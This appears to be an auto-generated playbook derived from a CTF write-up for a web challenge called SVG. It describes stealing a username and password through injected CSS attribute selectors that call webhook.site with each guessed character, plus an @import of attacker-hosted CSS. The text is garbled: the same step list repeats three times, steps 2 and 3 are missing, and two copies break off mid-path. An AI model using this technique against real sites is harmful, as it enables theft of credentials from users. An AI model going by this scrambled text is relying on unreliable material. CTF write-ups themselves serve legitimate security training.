# SVG

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-3DA2BCA42110B5BC`
> Repository: L3AK-TEAM/L3akCTF2026-public
> Original path: web/SVG/solution/README.md
> Source: https://github.com/L3AK-TEAM/L3akCTF2026-public/blob/ef5544013db8fd89ad49bac55544f9c0ad12d755/web/SVG/solution/README.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** L 3 AkCTF 2026 Public
**Difficulty:** 

## Description

1. Use webhook and host this css file 4. Trigger the bot: on /brand-kit/{id} click Request Review. Wait for around 30s. 5. Read webhook.site: u? = first letter of username p? = first letter of password. 6. Extend one letter: in the webhook body, prepend the letter you learned to that field's selectors, e.g. after learning c for username, change every value^=" -> value^="c. Save. Click Request Review again -> get the next letter. Repeat until no new letters come. 7. Log in: go to /portal/{id}/login, type the recovered username + password and got flag

## Concept

1. Use webhook and host this css file 4. Trigger the bot: on /brand-kit/{id} click Request Review. Wait for around 30s. 5. Read webhook.site: u? = first letter of username p? = first letter of password. 6. Extend one letter: in the webhook body, prepend the letter you learned to that field's selectors, e.g. after learning c for username, change every value^=" -> value^="c. Save. Click Request Review again -> get the next letter. Repeat until no new letters come. 7. Log in: go to /portal/{id}/login, type the recovered username + password and got flag

## Objective

Reproduce the documented solution for SVG and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Author: Daffainfo
- Author: Daffainfo (command 2)

## Tools

file

## Phases

### analysis: Author: Daffainfo

1. Use webhook and host this css file 4. Trigger the bot: on /brand-kit/{id} click Request Review. Wait for around 30s. 5. Read webhook.site: u? = first letter of username p? = first letter of password. 6. Extend one letter: in the webhook body, prepend the letter you learned to that field's selectors, e.g. after learning c for username, change every value^=" -> value^="c. Save. Click Request Review again -> get the next letter. Repeat until no new letters come. 7. Log in: go to /portal/{id}/log

Documented artifact:
input#uname[value^="a"]{background:url("https://webhook.site/XXXX/u?a")}
input#uname[value^="b"]{background:url("https://webhook.site/XXXX/u?b")}
...one line per character, a-z A-Z 0-9 and symbols...
input#passwd[value^="a"]{background:url("https://webhook.site/XXXX/p?a")}
...same for passwd...

### analysis: Author: Daffainfo (command 2)

1. Use webhook and host this css file 4. Trigger the bot: on /brand-kit/{id} click Request Review. Wait for around 30s. 5. Read webhook.site: u? = first letter of username p? = first letter of password. 6. Extend one letter: in the webhook body, prepend the letter you learned to that field's selectors, e.g. after learning c for username, change every value^=" -> value^="c. Save. Click Request Review again -> get the next letter. Repeat until no new letters come. 7. Log in: go to /portal/{id}/log

Documented artifact:
@import "https://webhook.site/XXXX/x.css";

## Source

- Repository: `L3AK-TEAM/L3akCTF2026-public`
- Path: `web/SVG/solution/README.md`
- Commit: `ef5544013db8fd89ad49bac55544f9c0ad12d755`
- URL: https://github.com/L3AK-TEAM/L3akCTF2026-public/blob/ef5544013db8fd89ad49bac55544f9c0ad12d755/web/SVG/solution/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
